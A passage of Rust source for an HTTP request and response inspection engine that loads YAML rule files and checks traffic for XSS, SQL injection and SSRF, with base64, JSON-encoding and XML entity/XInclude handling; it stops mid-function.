#[derive(Deserialize)]
struct RuleFile {
    #[serde(default, deserialize_with = "deserialize_default_on_null")]
    version: i64,
    #[serde(default, deserialize_with = "deserialize_default_on_null")]
    kind: String,
    #[serde(default, deserialize_with = "deserialize_default_on_null")]
    patterns: Vec<Pattern>,
    #[serde(default, deserialize_with = "deserialize_default_on_null")]
    disable: Vec<String>,
}

#[derive(Default, Deserialize, Serialize)]
#[serde(default, rename_all = "PascalCase")]
pub struct Pattern {
    #[serde(alias = "name", deserialize_with = "deserialize_default_on_null")]
    name: String,
    #[serde(alias = "category", deserialize_with = "deserialize_default_on_null")]
    category: String,
    #[serde(alias = "pattern", deserialize_with = "deserialize_default_on_null")]
    pattern: String,
    #[serde(alias = "targets")]
    targets: Option<Vec<String>>,
    #[serde(alias = "severity", serialize_with = "serialize_empty_string")]
    severity: Option<String>,
    #[serde(alias = "description", serialize_with = "serialize_empty_string")]
    description: Option<String>,
    #[serde(
        alias = "min_status",
        default,
        deserialize_with = "deserialize_default_on_null"
    )]
    min_status: i64,
}

fn deserialize_default_on_null<'de, D, T>(deserializer: D) -> Result<T, D::Error>
where
    D: de::Deserializer<'de>,
    T: Deserialize<'de> + Default,
{
    Ok(Option::<T>::deserialize(deserializer)?.unwrap_or_default())
}

fn serialize_empty_string<S>(value: &Option<String>, serializer: S) -> Result<S::Ok, S::Error>
where
    S: Serializer,
{
    serializer.serialize_str(value.as_deref().unwrap_or_default())
}

#[derive(Deserialize, Serialize)]
pub struct RulePatterns {
    pub requests: Option<Vec<Pattern>>,
    pub responses: Option<Vec<Pattern>>,
    pub user_agents: Option<Vec<Pattern>>,
}

#[derive(Clone)]
pub struct Rule {
    pub name: String,
    pub category: String,
    pub severity: String,
    source_pattern: String,
    regex: Regex,
    maximum_match_bytes: Option<usize>,
    targets: Vec<Target>,
    targets_present: bool,
    min_status: u16,
    description: Option<String>,
}

impl Rule {
    fn matches(&self, input: &str) -> bool {
        self.regex.is_match(input)
    }

    fn matches_nonempty(&self, input: &str) -> bool {
        self.regex
            .find(input)
            .is_some_and(|matched| !matched.as_str().is_empty())
    }

    fn targets(&self, target: Target) -> bool {
        self.targets.is_empty() || self.targets.contains(&target)
    }

    fn response_targets(&self, target: Target) -> bool {
        if !self.targets_present || self.targets.is_empty() {
            target == Target::Body
        } else {
            self.targets.contains(&target)
        }
    }
}

#[derive(Clone, Default)]
pub struct RuleSet {
    requests: Vec<Rule>,
    responses: Vec<Rule>,
    user_agents: Vec<Rule>,
    request_patterns_present: bool,
    response_patterns_present: bool,
    user_agent_patterns_present: bool,
}

impl RuleSet {
    pub fn counts(&self) -> (usize, usize) {
        (self.requests.len(), self.responses.len())
    }

    pub fn enabled_inspection_rule_count(&self, categories: &HashMap<String, bool>) -> usize {
        let (requests, responses) = self.enabled_inspection_counts(categories);
        requests + responses
    }

    pub fn enabled_inspection_counts(&self, categories: &HashMap<String, bool>) -> (usize, usize) {
        let enabled = |rule: &&Rule| categories.get(&rule.category).copied().unwrap_or(true);
        (
            self.requests.iter().filter(enabled).count(),
            self.responses.iter().filter(enabled).count(),
        )
    }

    pub fn extend(
        &mut self,
        files: &[(PathBuf, Vec<u8>)],
        seen: &mut HashMap<String, String>,
        overlay: bool,
    ) -> Result<(), Box<dyn Error + Send + Sync>> {
        let mut disabled = HashMap::new();
        for (path, data) in files {
            let source_path = path.display().to_string();
            let doc: RuleFile = serde_yaml::from_slice(data)
                .map_err(|err| format!("parse rule file {source_path:?}: {err}"))?;
            if doc.version != 1 {
                return Err(format!(
                    "rule file {:?}: unsupported version {}",
                    path.display(),
                    doc.version
                )
                .into());
            }
            let kind = match doc.kind.as_str() {
                "request" => Kind::Request,
                "response" => Kind::Response,
                "user_agents" => Kind::UserAgents,
                _ => {
                    return Err(format!(
                        "rule file {:?}: kind must be \"request\", \"response\" or \"user_agents\"",
                        path.display()
                    )
                    .into());
                }
            };
            if !overlay && !doc.disable.is_empty() {
                return Err(format!(
                    "rule file {:?}: disable is only allowed in site rule files",
                    path.display()
                )
                .into());
            }
            if doc.patterns.is_empty() && doc.disable.is_empty() {
                return Err(
                    format!("rule file {:?}: patterns cannot be empty", path.display()).into(),
                );
            }
            for name in doc.disable {
                disabled.insert(name, source_path.clone());
            }
            self.add_patterns(kind, doc.patterns, seen, Some(&source_path))?;
        }
        if let Some((name, path)) = disabled.iter().find(|(name, _)| !seen.contains_key(*name)) {
            return Err(
                format!("rule file {path:?}: disable references unknown rule {name:?}").into(),
            );
        }
        for list in [
            &mut self.requests,
            &mut self.responses,
            &mut self.user_agents,
        ] {
            list.retain(|rule| !disabled.contains_key(&rule.name));
        }
        Ok(())
    }

    fn add_patterns(
        &mut self,
        kind: Kind,
        patterns: impl IntoIterator<Item = Pattern>,
        seen: &mut HashMap<String, String>,
        source_path: Option<&str>,
    ) -> Result<(), Box<dyn Error + Send + Sync>> {
        for (index, pattern) in patterns.into_iter().enumerate() {
            let error = |message: String| match source_path {
                Some(path) => format!("rule file {path:?} pattern {index}: {message}"),
                None => format!("stored rules pattern {index}: {message}"),
            };
            if pattern.name.trim().is_empty() {
                return Err(error("name is required".into()).into());
            }
            if pattern.category.trim().is_empty() {
                return Err(error("category is required".into()).into());
            }
            if pattern.pattern.is_empty() {
                return Err(error("pattern is required".into()).into());
            }
            if pattern.pattern.len() > MAX_RULE_PATTERN_BYTES {
                return Err(error("pattern exceeds 16384 bytes".into()).into());
            }
            let severity = pattern
                .severity
                .as_deref()
                .unwrap_or("")
                .trim()
                .chars()
                .map(|character| character.to_lowercase().next().unwrap_or(character))
                .collect::<String>();
            let severity = if severity.is_empty() {
                "medium".into()
            } else {
                severity
            };
            if !matches!(severity.as_str(), "low" | "medium" | "high" | "critical") {
                return Err(error(format!("unsupported severity {severity:?}")).into());
            }
            let source_pattern = pattern.pattern.clone();
            let translated_pattern = go_regex_pattern(&source_pattern);
            let mut parser = ParserBuilder::new();
            let parsed_hir = parser
                .octal(true)
                .nest_limit(GO_REGEX_NEST_LIMIT)
                .build()
                .parse(&translated_pattern)
                .ok();
            let maximum_match_bytes = parsed_hir
                .as_ref()
                .and_then(|hir| hir.properties().maximum_len());
            if parsed_hir
                .as_ref()
                .and_then(|hir| hir.properties().minimum_len())
                == Some(0)
            {
                return Err(error("pattern must match at least one byte".into()).into());
            }
            let regex = RegexBuilder::new(&translated_pattern)
                .octal(true)
                .nest_limit(GO_REGEX_NEST_LIMIT)
                .size_limit(GO_REGEX_SIZE_LIMIT)
                .build()
                .map_err(|err| {
                    error(format!(
                        "invalid regex: {}",
                        go_regex_error(&source_pattern, err)
                    ))
                })?;
            if pattern.min_status != 0 && !(100..=599).contains(&pattern.min_status) {
                return Err(error("min_status must be an HTTP status code".into()).into());
            }
            let targets_present = pattern.targets.is_some();
            let targets = pattern
                .targets
                .unwrap_or_default()
                .into_iter()
                .map(|value| {
                    Target::parse(&value)
                        .ok_or_else(|| error(format!("unsupported target {value:?}")))
                })
                .collect::<Result<Vec<_>, _>>()?;
            if kind == Kind::Response
                && targets_present
                && (targets.is_empty()
                    || targets
                        .iter()
                        .any(|target| !matches!(target, Target::Body | Target::Headers)))
            {
                return Err(
                    error("response targets must include body and/or headers".into()).into(),
                );
            }
            if let Some(previous) = seen.get(&pattern.name) {
                if let Some(path) = source_path {
                    return Err(format!(
                        "duplicate rule name {:?} in {:?} and {:?}",
                        pattern.name, previous, path
                    )
                    .into());
                }
                return Err(error(format!("duplicate rule name {:?}", pattern.name)).into());
            }
            seen.insert(
                pattern.name.clone(),
                source_path.unwrap_or("stored rules").to_owned(),
            );
            let rule = Rule {
                name: pattern.name,
                category: pattern.category,
                severity,
                source_pattern,
                regex,
                maximum_match_bytes,
                targets,
                targets_present,
                min_status: pattern.min_status as u16,
                description: pattern.description,
            };
            match kind {
                Kind::Request => {
                    self.request_patterns_present = true;
                    self.requests.push(rule);
                }
                Kind::Response => {
                    self.response_patterns_present = true;
                    self.responses.push(rule);
                }
                Kind::UserAgents => {
                    self.user_agent_patterns_present = true;
                    self.user_agents.push(rule);
                }
            }
        }
        Ok(())
    }

    pub fn from_patterns(patterns: RulePatterns) -> Result<Self, Box<dyn Error + Send + Sync>> {
        let requests_present = patterns.requests.is_some();
        let responses_present = patterns.responses.is_some();
        let user_agents_present = patterns.user_agents.is_some();
        let mut set = Self {
            request_patterns_present: requests_present,
            response_patterns_present: responses_present,
            user_agent_patterns_present: user_agents_present,
            ..Self::default()
        };
        let mut seen = HashMap::new();
        for (kind, entries) in [
            (Kind::Request, patterns.requests),
            (Kind::Response, patterns.responses),
            (Kind::UserAgents, patterns.user_agents),
        ] {
            set.add_patterns(kind, entries.into_iter().flatten(), &mut seen, None)?;
        }
        Ok(set)
    }

    pub fn patterns(&self) -> RulePatterns {
        let patterns = |rules: &[Rule]| {
            rules
                .iter()
                .map(|rule| Pattern {
                    name: rule.name.clone(),
                    category: rule.category.clone(),
                    pattern: rule.source_pattern.clone(),
                    targets: rule.targets_present.then(|| {
                        rule.targets
                            .iter()
                            .map(|target| target.as_str().to_owned())
                            .collect()
                    }),
                    severity: Some(rule.severity.clone()),
                    description: Some(rule.description.clone().unwrap_or_default()),
                    min_status: i64::from(rule.min_status),
                })
                .collect::<Vec<_>>()
        };
        RulePatterns {
            requests: self
                .request_patterns_present
                .then(|| patterns(&self.requests)),
            responses: self
                .response_patterns_present
                .then(|| patterns(&self.responses)),
            user_agents: self
                .user_agent_patterns_present
                .then(|| patterns(&self.user_agents)),
        }
    }

    pub fn categories(&self) -> impl Iterator<Item = &str> {
        self.requests
            .iter()
            .chain(&self.responses)
            .chain(&self.user_agents)
            .map(|rule| rule.category.as_str())
    }

    pub fn names(&self) -> impl Iterator<Item = &str> {
        self.requests
            .iter()
            .chain(&self.responses)
            .chain(&self.user_agents)
            .map(|rule| rule.name.as_str())
    }

    pub fn request_head(&self, uri: &Uri, headers: &HeaderMap, scope: &Scope<'_>) -> Option<&Rule> {
        self.request_sample(uri, headers, &[], "", scope)
    }

    pub fn request_sample(
        &self,
        uri: &Uri,
        headers: &HeaderMap,
        body: &[u8],
        media: &str,
        scope: &Scope<'_>,
    ) -> Option<&Rule> {
        self.request_sample_parts(uri.path(), uri.query(), headers, body, media, scope)
    }

    pub fn request_sample_parts(
        &self,
        raw_path: &str,
        query: Option<&str>,
        headers: &HeaderMap,
        body: &[u8],
        media: &str,
        scope: &Scope<'_>,
    ) -> Option<&Rule> {
        let body = (!body.is_empty()).then(|| inspectable_text(body, media));
        if self.requests.is_empty() {
            return body
                .as_deref()
                .and_then(|body| self.stored_leak(body, scope));
        }
        let decoded_path = percent_decode_str(raw_path).decode_utf8_lossy();
        let mut inputs = vec![
            (Target::Path, decode(raw_path)),
            (Target::Path, decode(&decoded_path)),
        ];
        if let Some(query) = query {
            push_decoded_request_input(&mut inputs, Target::Query, query);
        }
        let mut raw_url_inputs = Vec::new();
        let mut names = headers.keys().collect::<Vec<_>>();
        names.sort_unstable_by_key(|name| name.as_str());
        for name in names {
            let canonical = canonical_header_name(name.as_str());
            for value in headers.get_all(name) {
                let value = String::from_utf8_lossy(value.as_bytes());
                if value.is_empty() {
                    continue;
                }
                raw_url_inputs.extend(
                    ssrf_url_targets(&value)
                        .into_iter()
                        .map(|target_value| (Target::Headers, target_value)),
                );
                push_decoded_request_input(
                    &mut inputs,
                    Target::Headers,
                    &format!("{canonical}: {value}"),
                );
            }
        }
        if let Some(body) = &body {
            push_decoded_request_input(&mut inputs, Target::Body, body);
        }
        let base64_inputs = inputs
            .iter()
            .flat_map(|(target, value)| {
                base64_targets(value, false)
                    .into_iter()
                    .map(|decoded| (*target, decoded))
            })
            .collect::<Vec<_>>();
        let base64_url_inputs = base64_inputs
            .iter()
            .filter_map(|(target, value)| {
                let decoded = decode_request_url_layers(value);
                (decoded != *value).then_some((*target, decoded))
            })
            .collect::<Vec<_>>();
        inputs.extend(base64_inputs);
        inputs.extend(base64_url_inputs);
        let scan_xss = self.requests.iter().any(|rule| {
            rule.category == "xss"
                && inputs
                    .iter()
                    .any(|(target, _)| rule.targets(*target) && scope.permits(rule, Some(*target)))
        });
        let sqli_targets = inputs
            .iter()
            .filter_map(|(target, value)| {
                let enabled = self.requests.iter().any(|rule| {
                    rule.category == "sql_injection"
                        && rule.targets(*target)
                        && scope.permits(rule, Some(*target))
                });
                (enabled && crate::libinjection::is_sqli(value.as_bytes()).unwrap_or(false))
                    .then_some(*target)
            })
            .collect::<Vec<_>>();
        let xss_inputs = if scan_xss {
            inputs
                .iter()
                .flat_map(|(target, value)| {
                    xss_entity_targets(value)
                        .into_iter()
                        .map(|value| (*target, value))
                })
                .collect::<Vec<_>>()
        } else {
            Vec::new()
        };
        let mut url_inputs = Vec::new();
        url_inputs.extend(raw_url_inputs);
        for (target, value) in &inputs {
            url_inputs.extend(
                ssrf_url_targets(value)
                    .into_iter()
                    .map(|target_value| (*target, target_value)),
            );
        }
        url_inputs.extend(
            ssrf_url_targets(raw_path)
                .into_iter()
                .map(|value| (Target::Path, value)),
        );
        if let Some(query) = query {
            url_inputs.extend(
                ssrf_url_targets(query)
                    .into_iter()
                    .map(|value| (Target::Query, value)),
            );
        }
        if let Some(body) = &body {
            url_inputs.extend(
                ssrf_url_targets(body)
                    .into_iter()
                    .map(|value| (Target::Body, value)),
            );
        }
        self.requests
            .iter()
            .find(|rule| {
                let matches_input = inputs.iter().any(|(target, value)| {
                    rule.targets(*target)
                        && scope.permits(rule, Some(*target))
                        && rule.matches_nonempty(value)
                });
                matches_input
                    || (rule.category == "sql_injection"
                        && sqli_targets.iter().any(|target| {
                            rule.targets(*target) && scope.permits(rule, Some(*target))
                        }))
                    || (rule.category == "xss"
                        && xss_inputs.iter().any(|(target, value)| {
                            rule.targets(*target)
                                && scope.permits(rule, Some(*target))
                                && rule.matches_nonempty(value)
                        }))
                    || (rule.category == "ssrf"
                        && url_inputs.iter().any(|(target, value)| {
                            rule.targets(*target)
                                && scope.permits(rule, Some(*target))
                                && rule.matches_nonempty(value)
                        }))
            })
            .or_else(|| {
                body.as_deref()
                    .and_then(|body| self.stored_leak(body, scope))
            })
    }

    pub fn user_agent(&self, value: &str, scope: &Scope<'_>) -> Option<&Rule> {
        self.user_agents
            .iter()
            .find(|rule| scope.permits(rule, Some(Target::Headers)) && rule.matches(value))
    }

    pub fn has_request_body_rules(&self, scope: &Scope<'_>) -> bool {
        self.requests
            .iter()
            .any(|rule| rule.targets(Target::Body) && scope.permits(rule, Some(Target::Body)))
            || self.responses.iter().any(|rule| {
                rule.min_status == 0
                    && rule.response_targets(Target::Body)
                    && scope.permits(rule, Some(Target::Body))
            })
    }

    pub fn request_body_requires_full_buffer(&self, scope: &Scope<'_>) -> bool {
        self.requests.iter().any(|rule| {
            rule.targets(Target::Body)
                && scope.permits(rule, Some(Target::Body))
                && rule
                    .maximum_match_bytes
                    .is_none_or(|width| width > MAX_RULE_PATTERN_BYTES)
        }) || self.responses.iter().any(|rule| {
            rule.min_status == 0
                && rule.response_targets(Target::Body)
                && scope.permits(rule, Some(Target::Body))
                && rule
                    .maximum_match_bytes
                    .is_none_or(|width| width > MAX_RULE_PATTERN_BYTES)
        })
    }

    pub fn max_request_body_match_bytes(&self) -> Option<usize> {
        let mut maximum = Some(0);
        for rule in self
            .requests
            .iter()
            .filter(|rule| rule.targets(Target::Body))
            .chain(
                self.responses
                    .iter()
                    .filter(|rule| rule.min_status == 0 && rule.response_targets(Target::Body)),
            )
        {
            maximum = maximum
                .zip(rule.maximum_match_bytes)
                .map(|(left, right)| left.max(right));
            if maximum.is_none() {
                break;
            }
        }
        maximum
    }

    pub fn max_response_body_match_bytes(&self) -> Option<usize> {
        self.responses
            .iter()
            .filter(|rule| rule.response_targets(Target::Body))
            .fold(Some(0), |maximum, rule| {
                maximum
                    .zip(rule.maximum_match_bytes)
                    .map(|(left, right)| left.max(right))
            })
    }

    pub fn max_response_body_match_bytes_for(
        &self,
        status: u16,
        scope: &Scope<'_>,
    ) -> Option<usize> {
        self.responses
            .iter()
            .filter(|rule| {
                status >= rule.min_status
                    && rule.response_targets(Target::Body)
                    && scope.permits(rule, Some(Target::Body))
            })
            .fold(Some(0), |maximum, rule| {
                maximum
                    .zip(rule.maximum_match_bytes)
                    .map(|(left, right)| left.max(right))
            })
    }

    pub fn request_body(&self, body: &[u8], media: &str, scope: &Scope<'_>) -> Option<&Rule> {
        self.request_body_inner(body, media, scope, false)
    }

    pub fn request_body_window(
        &self,
        body: &[u8],
        media: &str,
        scope: &Scope<'_>,
    ) -> Option<&Rule> {
        self.request_body_inner(body, media, scope, true)
    }

    fn request_body_inner(
        &self,
        body: &[u8],
        media: &str,
        scope: &Scope<'_>,
        align_partial_prefix: bool,
    ) -> Option<&Rule> {
        let text = inspectable_text(body, media);
        let decoded = decode(&text);
        let body_rules = self
            .requests
            .iter()
            .enumerate()
            .filter(|(_, rule)| {
                rule.targets(Target::Body) && scope.permits(rule, Some(Target::Body))
            })
            .collect::<Vec<_>>();
        if body_rules.is_empty() {
            return self.stored_leak(&text, scope);
        }
        let scan_xss = body_rules.iter().any(|(_, rule)| rule.category == "xss");
        let scan_ssrf = body_rules.iter().any(|(_, rule)| rule.category == "ssrf");
        let scan_sqli = body_rules
            .iter()
            .any(|(_, rule)| rule.category == "sql_injection");
        let xss_inputs = if scan_xss {
            xss_entity_targets(&decoded)
        } else {
            Vec::new()
        };
        let mut url_inputs = if scan_ssrf {
            let mut inputs = ssrf_url_targets(&text);
            inputs.extend(ssrf_url_targets(&decoded));
            inputs
        } else {
            Vec::new()
        };
        if scan_ssrf {
            url_inputs.extend(ssrf_url_targets(&decoded));
        }
        let sqli_match = scan_sqli
            && (crate::libinjection::is_sqli(text.as_bytes()).unwrap_or(false)
                || crate::libinjection::is_sqli(decoded.as_bytes()).unwrap_or(false));
        let mut matched = body_rules.iter().find_map(|(index, rule)| {
            (rule.matches_nonempty(&decoded)
                || (rule.category == "sql_injection" && sqli_match)
                || (rule.category == "xss"
                    && xss_inputs.iter().any(|input| rule.matches_nonempty(input)))
                || (rule.category == "ssrf"
                    && url_inputs.iter().any(|url| rule.matches_nonempty(url))))
            .then_some(*index)
        });
        if matched == Some(0) {
            return matched.map(|index| &self.requests[index]);
        }
        for input in [&*text, decoded.as_str()] {
            visit_base64_targets(input, align_partial_prefix, |candidate| {
                let xss_inputs = if scan_xss {
                    xss_entity_targets(candidate)
                } else {
                    Vec::new()
                };
                let url_inputs = if scan_ssrf {
                    ssrf_url_targets(candidate)
                } else {
                    Vec::new()
                };
                let sqli_match = scan_sqli
                    && crate::libinjection::is_sqli(candidate.as_bytes()).unwrap_or(false);
                for (index, rule) in &body_rules {
                    if matched.is_some_and(|matched| *index >= matched) {
                        continue;
                    }
                    if rule.matches_nonempty(candidate)
                        || (rule.category == "sql_injection" && sqli_match)
                        || (rule.category == "xss"
                            && xss_inputs.iter().any(|input| rule.matches_nonempty(input)))
                        || (rule.category == "ssrf"
                            && url_inputs.iter().any(|url| rule.matches_nonempty(url)))
                    {
                        matched = Some(*index);
                        if matched == Some(0) {
                            return false;
                        }
                    }
                }
                true
            });
            if matched == Some(0) {
                break;
            }
        }
        matched
            .map(|index| &self.requests[index])
            .or_else(|| self.stored_leak(&text, scope))
    }

    fn stored_leak(&self, text: &str, scope: &Scope<'_>) -> Option<&Rule> {
        self.responses.iter().find(|rule| {
            rule.min_status == 0
                && rule.response_targets(Target::Body)
                && scope.permits(rule, Some(Target::Body))
                && rule.matches(text)
        })
    }

    pub fn has_response_rules(&self, status: u16, scope: &Scope<'_>) -> bool {
        self.has_response_body_rules(status, scope) || self.has_response_header_rules(status, scope)
    }

    pub fn has_response_body_rules(&self, status: u16, scope: &Scope<'_>) -> bool {
        self.responses.iter().any(|rule| {
            status >= rule.min_status
                && rule.response_targets(Target::Body)
                && scope.permits(rule, Some(Target::Body))
        })
    }

    pub fn has_response_header_rules(&self, status: u16, scope: &Scope<'_>) -> bool {
        self.responses.iter().any(|rule| {
            status >= rule.min_status
                && rule.response_targets(Target::Headers)
                && scope.permits(rule, Some(Target::Headers))
        })
    }

    pub fn has_response_header_targets(&self) -> bool {
        self.responses
            .iter()
            .any(|rule| rule.response_targets(Target::Headers))
    }

    pub fn response_headers(
        &self,
        status: u16,
        headers: &HeaderMap,
        scope: &Scope<'_>,
    ) -> Option<&Rule> {
        let mut names = headers.keys().collect::<Vec<_>>();
        names.sort_unstable_by_key(|name| name.as_str());
        self.responses.iter().find(|rule| {
            status >= rule.min_status
                && rule.response_targets(Target::Headers)
                && scope.permits(rule, Some(Target::Headers))
                && names.iter().any(|name| {
                    let prefix = canonical_header_name(name.as_str());
                    headers.get_all(*name).iter().any(|value| {
                        let value = String::from_utf8_lossy(value.as_bytes());
                        rule.matches_nonempty(&format!("{prefix}: {value}"))
                    })
                })
        })
    }

    pub fn response_body(&self, status: i64, body: &[u8], scope: &Scope<'_>) -> Option<&Rule> {
        self.response_body_media(status, body, "text/plain", scope)
    }

    pub fn response_body_media(
        &self,
        status: i64,
        body: &[u8],
        media: &str,
        scope: &Scope<'_>,
    ) -> Option<&Rule> {
        self.response_body_media_inner(status, body, media, scope, false)
    }

    pub fn response_body_media_window(
        &self,
        status: i64,
        body: &[u8],
        media: &str,
        scope: &Scope<'_>,
        continuation: bool,
    ) -> Option<&Rule> {
        self.response_body_media_inner(status, body, media, scope, continuation)
    }

    fn response_body_media_inner(
        &self,
        status: i64,
        body: &[u8],
        media: &str,
        scope: &Scope<'_>,
        continuation: bool,
    ) -> Option<&Rule> {
        let text = inspectable_text(body, media);
        if let Some(rule) = self.response_body_text_rule(status, &text, scope) {
            return Some(rule);
        }
        let mut matched = None;
        visit_base64_targets(&text, continuation, |decoded| {
            matched = self.response_body_text_rule(status, decoded, scope);
            matched.is_none()
        });
        matched
    }

    fn response_body_text_rule<'a>(
        &'a self,
        status: i64,
        text: &str,
        scope: &Scope<'_>,
    ) -> Option<&'a Rule> {
        self.responses.iter().find(|rule| {
            (status <= 0 || status >= i64::from(rule.min_status))
                && rule.response_targets(Target::Body)
                && scope.permits(rule, Some(Target::Body))
                && rule.matches_nonempty(text)
        })
    }
}

pub fn inspectable_text<'a>(body: &'a [u8], media: &str) -> std::borrow::Cow<'a, str> {
    let source = json_source(body);
    if media.contains("json") || json_candidate_text(&source) {
        let normalized_json_seq;
        let json_body = if media.trim() == "application/json-seq" {
            normalized_json_seq = source
                .chars()
                .filter(|character| *character != '\u{1e}')
                .collect::<String>();
            normalized_json_seq.as_bytes()
        } else {
            source.as_bytes()
        };
        if let Ok(parsed) = json_text_documents(json_body) {
            return parsed.into();
        }
        return source;
    }
    if media.contains("xml") {
        return inspectable_xml(body);
    }
    source
}

pub fn json_candidate(body: &[u8]) -> bool {
    json_candidate_text(&json_source(body))
}

fn json_candidate_text(source: &str) -> bool {
    let trimmed = source.trim_start_matches('\u{FEFF}').trim_start();
    trimmed.starts_with('{') || trimmed.starts_with('[') || trimmed.starts_with('"')
}

fn json_source(body: &[u8]) -> std::borrow::Cow<'_, str> {
    if let Some(body) = body.strip_prefix(&[0xEF, 0xBB, 0xBF]) {
        return String::from_utf8_lossy(body);
    }
    let (encoding, offset) = if body.starts_with(&[0x00, 0x00, 0xFE, 0xFF]) {
        (Some(JsonEncoding::Utf32Be), 4)
    } else if body.starts_with(&[0xFF, 0xFE, 0x00, 0x00]) {
        (Some(JsonEncoding::Utf32Le), 4)
    } else if body.starts_with(&[0xFE, 0xFF]) {
        (Some(JsonEncoding::Utf16Be), 2)
    } else if body.starts_with(&[0xFF, 0xFE]) {
        (Some(JsonEncoding::Utf16Le), 2)
    } else if body.len() >= 4 && body[..3] == [0, 0, 0] {
        (Some(JsonEncoding::Utf32Be), 0)
    } else if body.len() >= 4 && body[1..].starts_with(&[0, 0, 0]) {
        (Some(JsonEncoding::Utf32Le), 0)
    } else if body.len() >= 4 && body[0] == 0 && body[2] == 0 {
        (Some(JsonEncoding::Utf16Be), 0)
    } else if body.len() >= 4 && body[1] == 0 && body[3] == 0 {
        (Some(JsonEncoding::Utf16Le), 0)
    } else {
        (None, 0)
    };
    let Some(encoding) = encoding else {
        return String::from_utf8_lossy(body);
    };
    let bytes = &body[offset..];
    match encoding {
        JsonEncoding::Utf16Be | JsonEncoding::Utf16Le => {
            let big_endian = encoding == JsonEncoding::Utf16Be;
            let units = bytes
                .chunks_exact(2)
                .map(|pair| {
                    let pair = [pair[0], pair[1]];
                    if big_endian {
                        u16::from_be_bytes(pair)
                    } else {
                        u16::from_le_bytes(pair)
                    }
                })
                .collect::<Vec<_>>();
            let mut text = String::from_utf16_lossy(&units);
            if bytes.len() % 2 != 0 {
                text.push('\u{FFFD}');
            }
            text.into()
        }
        JsonEncoding::Utf32Be | JsonEncoding::Utf32Le => {
            let big_endian = encoding == JsonEncoding::Utf32Be;
            let mut text = String::with_capacity(bytes.len() / 2);
            for chunk in bytes.chunks_exact(4) {
                let value = [chunk[0], chunk[1], chunk[2], chunk[3]];
                let codepoint = if big_endian {
                    u32::from_be_bytes(value)
                } else {
                    u32::from_le_bytes(value)
                };
                text.push(char::from_u32(codepoint).unwrap_or('\u{FFFD}'));
            }
            if bytes.len() % 4 != 0 {
                text.push('\u{FFFD}');
            }
            text.into()
        }
    }
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum JsonEncoding {
    Utf16Be,
    Utf16Le,
    Utf32Be,
    Utf32Le,
}

pub fn xml_contains_unsupported_entities(body: &[u8]) -> bool {
    let Some(source) = xml_source(body) else {
        return true;
    };
    let bytes = source.as_bytes();
    let mut position = 0;
    while position < bytes.len() {
        let rest = &bytes[position..];
        let skipped = if rest.starts_with(b"<!--") {
            find_xml_terminator(rest, b"-->")
        } else if rest.starts_with(b"<![CDATA[") {
            find_xml_terminator(rest, b"]]>")
        } else if rest.starts_with(b"<?") {
            find_xml_terminator(rest, b"?>")
        } else {
            None
        };
        if let Some(length) = skipped {
            position += length;
            continue;
        }
        if rest.starts_with(b"<!--")
            || rest.starts_with(b"<![CDATA[")
            || rest.starts_with(b"<?")
            || rest.starts_with(b"<!DOCTYPE")
            || rest.starts_with(b"<!ENTITY")
            || rest.starts_with(b"<!")
        {
            return true;
        }
        if rest[0] == b'<' {
            position += 1;
            let mut quote = None;
            let mut closed = false;
            while position < bytes.len() {
                let byte = bytes[position];
                match quote {
                    Some(mark) if byte == mark => {
                        quote = None;
                        position += 1;
                    }
                    Some(_) if byte == b'<' => return true,
                    Some(_) if byte == b'&' => {
                        let Some(end) = xml_reference_end(bytes, position) else {
                            return true;
                        };
                        position = end;
                    }
                    Some(_) => position += 1,
                    None if byte == b'>' => {
                        closed = true;
                        position += 1;
                        break;
                    }
                    None if byte == b'<' || byte == b'&' => return true,
                    None if matches!(byte, b'\'' | b'"') => {
                        quote = Some(byte);
                        position += 1;
                    }
                    None => position += 1,
                }
            }
            if !closed || quote.is_some() {
                return true;
            }
            continue;
        }
        if rest[0] == b'&' {
            let Some(end) = xml_reference_end(bytes, position) else {
                return true;
            };
            position = end;
        } else {
            let character = source[position..].chars().next().expect("XML text remains");
            position += character.len_utf8();
        }
    }
    false
}

pub fn xml_contains_xinclude(body: &[u8]) -> bool {
    const XINCLUDE_NAMESPACE: &str = "http://www.w3.org/2001/XInclude";
    let Some(source) = xml_source(body) else {
        return true;
    };
    let source = source.as_ref();
    let bytes = source.as_bytes();
    let mut tags = Vec::<String>::new();
    let mut position = 0;
    while position < bytes.len() {
        let rest = &bytes[position..];
        let skipped = if rest.starts_with(b"<!--") {
            find_xml_terminator(rest, b"-->")
        } else if rest.starts_with(b"<![CDATA[") {
            find_xml_terminator(rest, b"]]>")
        } else if rest.starts_with(b"<?") {
            find_xml_terminator(rest, b"?>")
        } else {
            None
        };
        if let Some(length) = skipped {
            position += length;
            continue;
        }
        if rest.starts_with(b"<!--") || rest.starts_with(b"<![CDATA[") || rest.starts_with(b"<?") {
            return true;
        }
        if rest.first() != Some(&b'<') {
            position += source[position..]
                .chars()
                .next()
                .expect("XML content remains")
                .len_utf8();
            continue;
        }
        let start = position;
        position += 1;
        let mut quote = None;
        let mut closed = false;
        while position < bytes.len() {
            let byte = bytes[position];
            match quote {
                Some(mark) if byte == mark => quote = None,
                Some(_) => {}
                None if matches!(byte, b'\'' | b'"') => quote = Some(byte),
                None if byte == b'>' => {
                    position += 1;
                    closed = true;
                    break;
                }
                _ => {}
            }
            position += 1;
        }
        if !closed {
            return true;
        }
        tags.push(source[start..position].to_owned());
    }

    let mut namespace_scopes = Vec::<std::collections::HashSet<String>>::new();
    for tag in &tags {
        let Some((name, attributes)) = xml_tag_parts(tag) else {
            continue;
        };
        if name.starts_with('/') {
            namespace_scopes.pop();
            continue;
        }
        if name.starts_with('!') || name.starts_with('?') {
            continue;
        }
        let mut xinclude_prefixes = namespace_scopes.last().cloned().unwrap_or_default();
        for (attribute, value) in xml_tag_attributes(attributes) {
            let prefix = if attribute == "xmlns" {
                Some("")
            } else {
                attribute.strip_prefix("xmlns:")
            };
            if let Some(prefix) = prefix {
                if decode_xml_attribute_references(value) == XINCLUDE_NAMESPACE {
                    xinclude_prefixes.insert(prefix.to_owned());
                } else {
                    xinclude_prefixes.remove(prefix);
                }
            }
        }
        let (prefix, local) = name.split_once(':').unwrap_or(("", name));
        if local == "include" && xinclude_prefixes.contains(prefix) {
            return true;
        }
        if !tag.trim_end().ends_with("/>") {
            namespace_scopes.push(xinclude_prefixes);
        }
    }
    false
}

fn decode_xml_attribute_references(value: &str) -> String {
    let mut output = String::with_capacity(value.len());
    let mut position = 0;
    while position < value.len() {
        let rest = &value[position..];
        if let Some(after_ampersand) = rest.strip_prefix('&')
            && let Some(end) = after_ampersand.find(';')
        {
